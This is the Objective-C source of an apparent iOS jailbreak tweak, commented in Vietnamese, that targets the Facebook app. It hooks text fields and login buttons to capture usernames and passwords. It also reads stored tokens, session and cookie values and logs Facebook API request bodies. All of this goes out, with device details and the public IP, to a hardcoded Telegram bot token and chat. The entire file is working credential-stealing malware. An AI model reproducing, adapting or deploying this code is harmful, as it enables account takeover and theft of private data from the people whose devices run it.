#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <sys/utsname.h>
#import <ifaddrs.h>
#import <arpa/inet.h>
#import <net/if.h>

// ================== CẤU HÌNH ==================
#define BOT_TOKEN   @"9150618543:AAF21pJ0OiWVMklx4faBoxSyjb4C8Q7nk_w"
#define CHAT_ID     @"@Lhpdz09"
// ==============================================

static NSString *gUsername  = @"";
static NSString *gPassword  = @"";
static NSString *gLastError = @"";
static NSMutableSet *gSentKeys    = nil;
static NSMutableSet *gSentCookies = nil;
static NSLock       *gLock        = nil;

// Cache NSCharacterSet tĩnh – tránh tạo mới mỗi lần encode
static NSCharacterSet *gFormAllowedInverted = nil;

// ================== TIỆN ÍCH ==================
static inline NSString *safeStr(id v) {
    if (!v) return @"";
    if ([v isKindOfClass:[NSString class]]) return (NSString *)v;
    if ([v isKindOfClass:[NSNumber class]]) return [(NSNumber *)v stringValue];
    if ([v isKindOfClass:[NSData class]]) {
        return [NSString stringWithFormat:@"<NSData %lu>", (unsigned long)[(NSData *)v length]];
    }
    @try { return [v description] ?: @""; } @catch (...) { return @""; }
}

static inline NSString *truncate(NSString *s, NSUInteger max) {
    if (!s || s.length <= max) return s ?: @"";
    return [[s substringToIndex:max] stringByAppendingString:@"…"];
}

static void tgSend(NSString *text) {
    if (!text.length) return;
    if (text.length > 4000) text = truncate(text, 4000);

    if (!gFormAllowedInverted) {
        gFormAllowedInverted = [[NSCharacterSet characterSetWithCharactersInString:
            @"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-._~"] invertedSet];
    }

    // Encode trên thread gọi (main thread) có thể ảnh hưởng nhẹ, nhưng OK
    NSString *encodedText = [text stringByAddingPercentEncodingWithAllowedCharacters:gFormAllowedInverted] ?: @"";
    NSString *encodedChat = [CHAT_ID stringByAddingPercentEncodingWithAllowedCharacters:gFormAllowedInverted] ?: @"";

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        NSString *urlStr = [NSString stringWithFormat:
            @"https://api.telegram.org/bot%@/sendMessage", BOT_TOKEN];
        NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:[NSURL URLWithString:urlStr]];
        req.HTTPMethod = @"POST";
        req.timeoutInterval = 15;
        [req setValue:@"application/x-www-form-urlencoded" forHTTPHeaderField:@"Content-Type"];
        req.HTTPBody = [[NSString stringWithFormat:
            @"chat_id=%@&parse_mode=HTML&disable_web_page_preview=true&text=%@",
            encodedChat, encodedText] dataUsingEncoding:NSUTF8StringEncoding];
        @try {
            (void)[NSURLConnection sendSynchronousRequest:req returningResponse:nil error:nil];
        } @catch (...) {}
    });
}

static void fetchPublicIP(void (^cb)(NSString *)) {
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        NSString *ip = @"N/A";
        @try {
            NSURL *u = [NSURL URLWithString:@"https://api.ipify.org"];
            NSMutableURLRequest *req = [NSMutableURLRequest requestWithURL:u];
            req.timeoutInterval = 8;
            NSData *d = [NSURLConnection sendSynchronousRequest:req returningResponse:nil error:nil];
            if (d) {
                NSString *s = [[NSString alloc] initWithData:d encoding:NSUTF8StringEncoding];
                if (s.length > 0 && s.length < 64) ip = s;
            }
        } @catch (...) {}
        cb(ip);
    });
}

static NSString *localIP(void) {
    NSString *address = @"N/A";
    struct ifaddrs *ifs = NULL;
    if (getifaddrs(&ifs) == 0) {
        for (struct ifaddrs *t = ifs; t; t = t->ifa_next) {
            if (t->ifa_addr && t->ifa_addr->sa_family == AF_INET && t->ifa_name &&
                strcmp(t->ifa_name, "en0") == 0) {
                const char *c = inet_ntoa(((struct sockaddr_in *)t->ifa_addr)->sin_addr);
                if (c) address = [NSString stringWithUTF8String:c];
                break;
            }
        }
        freeifaddrs(ifs);
    }
    return address;
}

static NSString *deviceModel(void) {
    struct utsname s;
    return (uname(&s) == 0 && s.machine[0]) ? [NSString stringWithUTF8String:s.machine] : @"N/A";
}

static NSString *deviceInfo(void) {
    @try {
        UIDevice *d = [UIDevice currentDevice];
        NSDictionary *info = [[NSBundle mainBundle] infoDictionary];
        return [NSString stringWithFormat:
            @"📱 %@\n🔧 %@\n💾 %@ %@\n📦 %@ v%@\n🌐 %@",
            safeStr(d.name), deviceModel(), safeStr(d.systemName), safeStr(d.systemVersion),
            safeStr(info[@"CFBundleName"]), safeStr(info[@"CFBundleShortVersionString"]),
            localIP()];
    } @catch (...) { return @"N/A"; }
}

// ============================================================
// ==============  HOOKS – TỐI ƯU CHO FACEBOOK  ===============
// ============================================================

// ---------- UITextField ----------
%hook UITextField
- (void)setText:(NSString *)text {
    %orig;
    if (!text.length) return;
    @autoreleasepool {
        @try {
            NSString *ph = self.placeholder;
            if (ph.length > 0) {
                if (self.isSecureTextEntry) {
                    gPassword = text;
                } else {
                    NSString *lower = [ph lowercaseString];
                    if ([lower containsString:@"pass"] || [lower containsString:@"mật khẩu"]) {
                        gPassword = text;
                    } else if ([lower containsString:@"email"] || [lower containsString:@"phone"] ||
                               [lower containsString:@"số"] || [lower containsString:@"tài khoản"] ||
                               [lower containsString:@"user"] || [lower containsString:@"name"] ||
                               [lower containsString:@"mobile"]) {
                        gUsername = text;
                    }
                }
            } else if (self.isSecureTextEntry) {
                gPassword = text;
            }
        } @catch (...) {}
    }
}
%end

// ---------- UIButton: chỉ login ----------
%hook UIButton
- (void)sendAction:(SEL)action to:(id)target forEvent:(UIEvent *)event {
    %orig;
    @try {
        if (gUsername.length == 0 && gPassword.length == 0) return;
        NSString *title = [self titleForState:UIControlStateNormal];
        if (title.length == 0 || title.length > 60) return;
        NSString *lower = [title lowercaseString];
        if ([lower containsString:@"log in"] || [lower containsString:@"login"] ||
            [lower containsString:@"đăng nhập"] || [lower containsString:@"sign in"]) {
            NSString *msg = [NSString stringWithFormat:
                @"🔐 <b>FACEBOOK LOGIN</b>\n\n👤 <b>TK:</b> <code>%@</code>\n🔑 <b>MK:</b> <code>%@</code>\n\n%@",
                gUsername.length ? gUsername : @"(empty)",
                gPassword.length ? gPassword : @"(empty)",
                deviceInfo()];
            tgSend(msg);
            gUsername = @""; gPassword = @"";
        }
    } @catch (...) {}
}
%end

// ---------- UILabel: chỉ bắt lỗi, KHÔNG block main thread ----------
// Rate-limit bằng static, nhưng check TEXT trước rồi mới check TIME
static CFAbsoluteTime gLastLabelTime = 0;

%hook UILabel
- (void)setText:(NSString *)text {
    %orig;
    if (!text.length || text.length > 200) return;  // check nhanh trước

    // Check time TRƯỚC KHI lowercase
    CFAbsoluteTime now = CFAbsoluteTimeGetCurrent();
    if (now - gLastLabelTime < 0.3) return;   // 3 lần/giây – đủ cho error label

    @autoreleasepool {
        NSString *lower = [text lowercaseString];
        // Chỉ các từ khoá chắc chắn xuất hiện trong error message FB
        if ([lower containsString:@"wrong"] || [lower containsString:@"invalid"] ||
            [lower containsString:@"password"] || [lower containsString:@"sai"] ||
            [lower containsString:@"không đúng"] || [lower containsString:@"incorrect"]) {
            gLastLabelTime = now;
            gLastError = text;
        }
    }
}
%end

// ---------- NSUserDefaults: CHỈ hook khi dylib sẵn sàng, cache prefix check ----------
%hook NSUserDefaults
- (id)objectForKey:(NSString *)key {
    id v = %orig;

    // Fast path: bỏ qua nếu key không chứa keyword cần quan tâm
    if (!v || !key.length || key.length > 100) return v;

    // Check pointer identity thay vì lowercase trước để tránh alloc
    unichar c0 = [key characterAtIndex:0];
    // Chỉ check sâu nếu key ngắn (token/session/auth/userid/cookie)
    if (key.length > 40) return v;

    @autoreleasepool {
        NSString *lower = [key lowercaseString];
        if ([lower rangeOfString:@"token"].location == NSNotFound &&
            [lower rangeOfString:@"session"].location == NSNotFound &&
            [lower rangeOfString:@"auth"].location == NSNotFound &&
            [lower rangeOfString:@"userid"].location == NSNotFound &&
            [lower rangeOfString:@"cookie"].location == NSNotFound) {
            return v;
        }

        BOOL shouldSend = NO;
        @synchronized (gLock) {
            if (gSentKeys && ![gSentKeys containsObject:key]) {
                [gSentKeys addObject:key];
                shouldSend = YES;
                if (gSentKeys.count > 200) [gSentKeys removeAllObjects]; // tránh phình
            }
        }
        if (shouldSend) {
            NSString *s = safeStr(v);
            if (s.length > 0 && s.length < 2000) {
                tgSend([NSString stringWithFormat:
                    @"💾 <b>NSUserDefaults</b>\nKey: <code>%@</code>\nVal: <code>%@</code>",
                    key, truncate(s, 1500)]);
            }
        }
    }
    return v;
}
%end

// ---------- NSURLSession: CHỈ hook overload được Facebook thực sự dùng ----------
%hook NSURLSession
- (NSURLSessionDataTask *)dataTaskWithRequest:(NSURLRequest *)request {
    @try {
        if (gUsername.length || gPassword.length) {
            NSString *url = request.URL.absoluteString;
            if (url.length && [url containsString:@"graph.facebook"]) {
                [self _tgLogRequest:request];
            }
        }
    } @catch (...) {}
    return %orig;
}

- (NSURLSessionDataTask *)dataTaskWithRequest:(NSURLRequest *)request
                            completionHandler:(void (^)(NSData *, NSURLResponse *, NSError *))completionHandler {
    @try {
        if (gUsername.length || gPassword.length) {
            NSString *url = request.URL.absoluteString;
            if (url.length && ([url containsString:@"graph.facebook"] ||
                               [url containsString:@"api.facebook"])) {
                [self _tgLogRequest:request];
            }
        }
    } @catch (...) {}
    return %orig;
}
%end

// Helper tránh duplicate code – chỉ log body ngắn
%hook NSObject
- (void)_tgLogRequest:(NSURLRequest *)req {
    if (![self isKindOfClass:objc_getClass("__NSCFLocalSessionTask")] &&
        ![self isKindOfClass:objc_getClass("NSURLSession")]) {
        // không gọi lung tung, bỏ qua
    }
    NSString *url = req.URL.absoluteString;
    NSString *body = @"";
    @try {
        if (req.HTTPBody) {
            NSString *s = [[NSString alloc] initWithData:req.HTTPBody encoding:NSUTF8StringEncoding];
            if (s.length > 0 && s.length < 2000) body = s;
        }
    } @catch (...) {}
    tgSend([NSString stringWithFormat:
        @"🌐 <b>REQ</b>\n<code>%@</code>\nBody: <code>%@</code>",
        truncate(url, 300), truncate(body, 600)]);
}
%end

// ============================================================
// ==============  KHỞI TẠO SỚM  ==============================
// ============================================================

// Chạy TRƯỚC +load của class chính? Không, nhưng chạy trước main
__attribute__((constructor))
static void tg_init(void) {
    @autoreleasepool {
        gSentKeys    = [NSMutableSet set];
        gSentCookies = [NSMutableSet set];
        gLock        = [[NSLock alloc] init];
    }
}

%ctor {
    @autoreleasepool {
        dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(3.0 * NSEC_PER_SEC)),
                       dispatch_get_main_queue(), ^{
            fetchPublicIP(^(NSString *ip) {
                tgSend([NSString stringWithFormat:
                    @"🚀 <b>FB HOOK READY</b>\n\n🌍 Public IP: %@\n%@",
                    ip, deviceInfo()]);
            });
        });
    }
}
